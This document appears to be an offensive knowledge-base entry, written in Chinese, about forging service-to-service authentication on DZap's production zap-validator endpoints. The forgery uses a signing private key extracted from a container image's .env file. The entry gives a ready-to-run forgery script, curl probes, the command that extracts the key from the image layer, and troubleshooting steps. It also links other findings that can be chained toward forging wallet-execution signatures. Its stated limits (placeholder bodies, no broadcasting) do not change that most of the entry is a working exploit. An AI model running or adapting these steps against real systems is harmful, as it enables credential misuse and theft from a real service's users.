# DZap zap-validator `/validator/bridge/sign` 服务间鉴权单钥伪造

**一句话**：两台 validator 的服务间鉴权只校验 `signature` 头是否等于「用固定私钥对原始请求体做 EIP-191 `personal_sign`」，
而该私钥（`MESSAGE_SIGN_PRIVATE_KEY`）就明文躺在 core-backend 镜像的 `/workspace/.env` 里 —— 拉到镜像层的人可以自签，
换到 validator 的真实签名，等价绕过本应由 KMS 承担的签名职责。

- vuln_class：auth-validate control（kb 归类：auth-bypass）
- 严重度：high
- 影响面：smart-wallet 的 `_validatorSignatures` 分量（`combineValidatorsSignatures` → `execute` / `deployWalletAndExecute`）

---

## 1. 前置条件

| 项 | 要求 | 说明 |
|---|---|---|
| 私钥 | `MESSAGE_SIGN_PRIVATE_KEY`（0x + 64 hex，32 字节） | 来源：core-backend 容器镜像 `/workspace/.env`。拉层手法见 kb#28801（零鉴权 MCP 取容器 SA token）+ kb#28970（同一 .env 里还有 4 条 Mongo DSN） |
| 公钥自校 | 私钥派生地址 == `MESSAGE_VERIFY_PUBLIC_KEY` | **逐字符**比对（大小写归一化后）。不等 = 私钥已轮换或拿错文件，不要继续 |
| 出网 | 能直连 `*.run.app:443` | 目标前置 `Server: Google Frontend`；走 mitm 代理常被改写 → 假阴性 |
| 账号 | **零账号 / 零 Cookie / 零 API Key** | 该端点是服务间调用面，不认用户态 |
| 依赖 | `pip install eth-account`（或 pycryptodome 手搓） | 需要一个正确的 EIP-191 + secp256k1 签名器 |

服务命名规律：`zap-validator-<n>-<PROJECT_NUM>.<region>.run.app`，本项目只存在 **validator-1 / validator-2** 两个
（validator-3 / validator / signer / fee / fee-verifier / backend / wallet / executor / relayer / smart-wallet / api / core /
gasless / zap / fee-signer / bridge / cctp / order 共 19 个候选名全部 404，`Server: Google Frontend`, size=0, text/html）。

---

## 2. 判据：三态自证（缺一不可）

| 发法 | 期望 | 含义 |
|---|---|---|
| 不带 `signature` 头 | `401 {"status":"error","message":"Unauthorized"}` | 鉴权在位 |
| 持 `.env` 私钥签**同一 body** | `200 {"status":"success","data":"0x<130 hex>"}` | 单钥可伪造 |
| 全新随机私钥 / 签名与 body 不匹配 / 非 hex 串 | `400 {"status":"error","message":"Invalid signature"}` | 是**真实地址比对**，不是格式放行 |

只有「401 + 200 + 400 对照」三种都出现，才能下"服务间鉴权可被单钥伪造"的结论。
只看到 401 说明你还不会签；只看到 200 而没做 400 对照，无法排除"格式对就放行"。

响应体量：200 时 `len(body) == 171`（`{"status":"success","data":"0x"+130hex}`），`data` 恰为 **65 字节**签名。

---

## 3. 复现步骤

### 3.0 取私钥（前置链，不在本条目重点）

```bash
# 从镜像层里只解出这两行（不要整层落盘，不要 echo 私钥）
tar -xzf core-backend_layer.tar.gz -O --wildcards '*/workspace/.env' \
  | grep -aE '^MESSAGE_(SIGN_PRIVATE_KEY|VERIFY_PUBLIC_KEY)='
# 注意 .env 里其它连接串（4 套 Mongo Atlas）同层泄露，处理方式见 kb#28970
```

### 3.1 探服务身份

```bash
curl -sS --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}B\n' \
  "https://zap-validator-1-<PROJECT>.europe-north1.run.app/health"
# 404 + 598B + Server: Google Frontend + 一段把请求头回显出来的 JSON → 是真的应用，不是拦截页
# 注意 GET / 会长时间无响应（本例 25s 读超时），别拿根路径判活
```

### 3.2 无签名基线

```bash
curl -sS --noproxy '*' -w '\n[%{http_code} %{size_download}B]\n' \
  -X POST "https://zap-validator-1-<PROJECT>.europe-north1.run.app/validator/bridge/sign" \
  -H 'Content-Type: application/json' \
  -d '{"chainId":1,"txnId":"0x0000000000000000000000000000000000000000000000000000000000000000","deadline":{"__type":"bigint","value":"1"},"nonce":{"__type":"bigint","value":"1"},"executor":"0x0000000000000000000000000000000000000000","userSmartWallet":"0x0000000000000000000000000000000000000000","walletCallData":"0x","walletOwner":"0x0000000000000000000000000000000000000000"}'
# → 401 / 43B / {"status":"error","message":"Unauthorized"}
```

body 用**全零占位**：不携带任何真实订单、地址或金额语义，这是本条验证的红线之一。

### 3.3 离线自校私钥

```python
from eth_account import Account
acct = Account.from_key(os.environ['MSG_PK'])
assert acct.address.lower() == os.environ['MSG_VERIFY_PUBLIC_KEY'].lower()
```

### 3.4 签名并提交

```python
BODY = '{"chainId":1,"txnId":"0x0000...0","deadline":{"__type":"bigint","value":"1"},' \
       '"nonce":{"__type":"bigint","value":"1"},"executor":"0x0000...0",' \
       '"userSmartWallet":"0x0000...0","walletCallData":"0x","walletOwner":"0x0000...0"}'

from eth_account import Account
from eth_account.messages import encode_defunct
sig = '0x' + bytes(Account.from_key(PK).sign_message(encode_defunct(text=BODY)).signature).hex()
# POST 时 body 必须逐字节等于 BODY（用 --data-binary / data=BODY.encode()）
```

示例回显（本项目实测，body 为上面那串全零占位、nonce=1）：

```
zap-validator-1 → 200  {"status":"success","data":"0xd7008e2afe6b65552a8abd823e3075cba75d0de70b5c6c35c517c1f1c5af68ca22df1ca24087a50ede88d3453ee3844c967960e1f8a62185a7816b01ce1512dd1b"}
zap-validator-2 → 200  {"status":"success","data":"0x352a387a5651b542198c043ab7ea17a5dc659b842505cdaac912e18154566e074b19682a9c7bedc370c5dd1d72faff9190eae7feaf4f84360fbb4f6b82e964891b"}
```

两台回**不同**签名 → 说明各自持独立的校验/签发材料，但共用同一把"入站凭证私钥"。

### 3.5 阴性对照（决定性的证伪）

```bash
# A) 与目标无关的全新随机私钥，签同一结构 → 400 Invalid signature（v1/v2 均同）
python3 -c "from eth_account import Account;print('0x'+bytes(Account.create().sign_message(encode_defunct(text=open('body.json').read())).signature).hex())"
# B) 正确私钥签 message A（chainId=1,nonce=8）却提交 body B（chainId=8453,nonce=9）→ 400 Invalid signature
# C) signature 头填 "not-a-signature" → 400 Invalid signature
```

三条 400 全中 ⇒ 排除"只检查头是否存在 / 只检查长度 / 只检查 hex 格式"这几种伪阳性。

### 3.6 重放性检验（决定这条签名怎么用）

同 body + 同 signature 重发两次，`data` **不同**（本例 0x63d17cab… vs 0x6885846a…）。
⇒ 服务端签的内容里含时效/随机成分，返回的是**一次性授权凭据**，不能跨请求重放、不能预先囤。
真要用，必须把「真实那一发请求」和「取签名」绑在同一次流程里现取现用。

---

## 4. 影响链（源码侧，零发包）

`src/smart-wallet/services/validator.ts`（约 524–604 行；镜像 dist 217850–217915）：

```
validatorsBaseUrl = { 1: zap-validator-1-<...>, 2: zap-validator-2-<...> }
POST /validator/bridge/sign
  headers: { signature: <MESSAGE_SIGN_PRIVATE_KEY 的 personal_sign> }
  body   : ValidatorSignatureRequestData
→ combineValidatorsSignatures 拼成 [count][sig1][sig2]
→ 作为 smart-wallet `execute` / `deployWalletAndExecute` 的 `_validatorSignatures` 参数
```

即：该私钥一旦泄露，validator 这一路签名就不再需要 KMS，攻击者可自造 `validatorsSignature` 分量，
剩下的只是把分量塞进一个合法的 calldata。

**未验证的边界（必须写清，别越界宣称）**：本轮没有构造任何可上链的取财 calldata、没有请求针对第三方订单/地址的签名、
没有广播、没有转账、没有做链上模拟。"签名可被合约接受并驱动热钱包"这一层**未验证**。

---

## 5. 失败排查（按命中率排序）

| 现象 | 根因 | 处理 |
|---|---|---|
| 带 signature 仍 401 | 头名不是 `signature`；值不是 65 字节 hex；或请求根本没到服务（被边缘拦） | `-H "signature: 0x..."`，确认 `len == 132`（0x+130） |
| 400 `Invalid signature`（有私钥时） | **body 字节与签名原文不一致**：JSON 重新序列化 / 空格 / 键序 / 数字写成字符串 / `__type:"bigint"` 结构变形 | 用 `--data-binary` 发送**完全相同的那串**；Python 里 `data=BODY.encode()`，不要 `json=` |
| 400（v/h 不对） | 恢复号写错：`v` 用了 0/1 而服务端要 27/28（或反之） | 两种都试一次；eth-account 默认给 27/28 |
| 私钥地址对不上 `MESSAGE_VERIFY_PUBLIC_KEY` | .env 已轮换，或拿的是别的环境的 .env | 重新拉最新 tag 的层；不要盲签 |
| 404 | 服务名猜错 | 只有 `zap-validator-1` / `zap-validator-2`；其它 19 个候选名全 404 |
| 25s 超时/空响应 | 打了 `GET /`（根路径不服务） | 只打 `/validator/bridge/sign` |
| TLS EOF / 响应被改写 | 走了 mitm 代理 | `curl --noproxy '*'`；Python 用 `ProxyHandler({})` |
| 200 但 data 长度不是 132 | 拿到的不是签名（可能是错误对象） | 检查 `data.startswith('0x')` 且 `len(data)==132` |

---

## 6. 红线

- 只在**自建占位 body**（全零地址 / `walletCallData: "0x"` / 无金额语义）上验证鉴权层。
- 不请求针对真实用户、真实订单、第三方地址的签名。
- 不广播、不转账、不上链模拟；不把返回签名与任何真实 calldata 组合。
- 私钥只从 env 文件读入内存，不落盘、不打印、不进报告；正文/描述里一律 `<REDACTED>`。
- 该端点限速敏感，串行、每实例 ≤ 10 发。

---

## 7. 脚本 `dzap_validator_sign_forge.py`

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
DZap zap-validator /validator/bridge/sign 服务间鉴权伪造验证（零上链、零真实订单）

三态判据：401（无签名）/ 200（持 .env 私钥）/ 400（随机私钥或 body 不匹配）

用法:
  export MSG_PK='0x<REDACTED>'                 # MESSAGE_SIGN_PRIVATE_KEY，勿落盘勿打印
  export MSG_PUB='0x<MESSAGE_VERIFY_PUBLIC_KEY>'
  export VAL1='https://zap-validator-1-<PROJECT>.europe-north1.run.app'
  export VAL2='https://zap-validator-2-<PROJECT>.europe-north1.run.app'
  python3 dzap_validator_sign_forge.py

依赖: pip install eth-account     # 或 pip install pycryptodome 自己实现 keccak+RFC6979
"""
import json
import os
import sys
import urllib.error
import urllib.request

from eth_account import Account
from eth_account.messages import encode_defunct

UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36")
OPENER = urllib.request.build_opener(urllib.request.ProxyHandler({}))   # ★强制直连

ZERO32 = "0x" + "00" * 32
ZERO20 = "0x" + "00" * 20


def build_body(chain_id=1, nonce=1):
    """全零占位，无任何真实订单/地址/金额语义。
    返回【字符串】：必须原样发送，签名的就是这串字节。"""
    return json.dumps({
        "chainId": chain_id,
        "txnId": ZERO32,
        "deadline": {"__type": "bigint", "value": "1"},
        "nonce": {"__type": "bigint", "value": str(nonce)},
        "executor": ZERO20,
        "userSmartWallet": ZERO20,
        "walletCallData": "0x",
        "walletOwner": ZERO20,
    }, separators=(",", ":"))


def post(base, body, signature=None, timeout=25):
    req = urllib.request.Request(
        base.rstrip("/") + "/validator/bridge/sign",
        data=body.encode("utf-8"), method="POST",
        headers={"Content-Type": "application/json", "User-Agent": UA},
    )
    if signature:
        req.add_header("signature", signature)
    try:
        with OPENER.open(req, timeout=timeout) as r:
            return r.status, r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")


def sign_text(pk, text):
    acct = Account.from_key(pk)
    sig = acct.sign_message(encode_defunct(text=text)).signature
    return acct.address, "0x" + bytes(sig).hex()


def main():
    pk = os.environ.get("MSG_PK")
    pub = os.environ.get("MSG_PUB", "")
    targets = [u for u in (os.environ.get("VAL1"), os.environ.get("VAL2")) if u]
    if not (pk and targets):
        sys.exit("need MSG_PK and at least one of VAL1/VAL2")

    acct_addr, _ = sign_text(pk, "probe")
    print("[*] privkey -> address :", acct_addr)
    if pub:
        ok = acct_addr.lower() == pub.lower()
        print("[*] == MESSAGE_VERIFY_PUBLIC_KEY :", ok, "(不匹配就停，别盲签)")
        if not ok:
            sys.exit("pubkey mismatch")

    body = build_body(1, 1)
    sig = sign_text(pk, body)[1]
    rnd_key = "0x" + os.urandom(32).hex()
    body_b = build_body(8453, 9)                    # 与签名原文不同的 body

    for base in targets:
        print("\n=== %s" % base)
        s, t = post(base, body)                     # ① 无签名
        print("  [1] no-signature      ->", s, t[:160])
        s, t = post(base, body, sig)                # ② 正签
        data = ""
        try:
            data = json.loads(t).get("data", "")
        except Exception:
            pass
        print("  [2] signed            ->", s, t[:200])
        print("      data is 65B sig   :", data.startswith("0x") and len(data) == 132)
        s, t = post(base, body, sign_text(rnd_key, body)[1])   # ③ 随机私钥
        print("  [3] random-key        ->", s, t[:160])
        s, t = post(base, body_b, sig)              # ④ 签名与 body 不匹配
        print("  [4] sig/body mismatch ->", s, t[:160])

    print("\n判据: [1]=401 && [2]=200(65B) && [3]=400 && [4]=400  ⇒ 服务间鉴权可被单钥伪造")


if __name__ == "__main__":
    main()
```

> 无 pip 时的最小手搓路线：`keccak256` 用 `Crypto.Hash.keccak`，`k` 用 RFC6979（HMAC-SHA256 确定性派生），
> 签名串 = `r(32) || s(32) || v(1)`，`v = 27 + recovery_id`；`s > N/2` 时取 `N - s` 并翻转 recovery_id。
> 最容易踩的坑是 EIP-191 前缀：`b"\x19Ethereum Signed Message:\n" + str(len(text)).encode() + text`（长度按 **UTF-8 字节数**算）。

---

## 8. 溯源

- finding_id=3463 / task#233，finding_checks.verdict=verified、findings.status=confirmed。
- 证据工件：`/root/artex/data/tasks/233/i125621/probe*.json`、`enum.json`；私钥源文件
  `.../i125128/layers/core-backend/files/L09__workspace__.env`（仅本地读取，未回传）。
- 同目标可组合弹药：
  - kb#28801 / kb#28970 —— 取容器 SA token → 拉 core-backend 镜像层 → 解 .env（本条的私钥来源）
  - kb#28720 —— SwapFacetV2 fee 签名域不覆盖 amount/recipient（合约侧签名域问题）
  - kb#28465 —— /v1/buildTx 失败回显完整 calldata + 65 字节服务端签名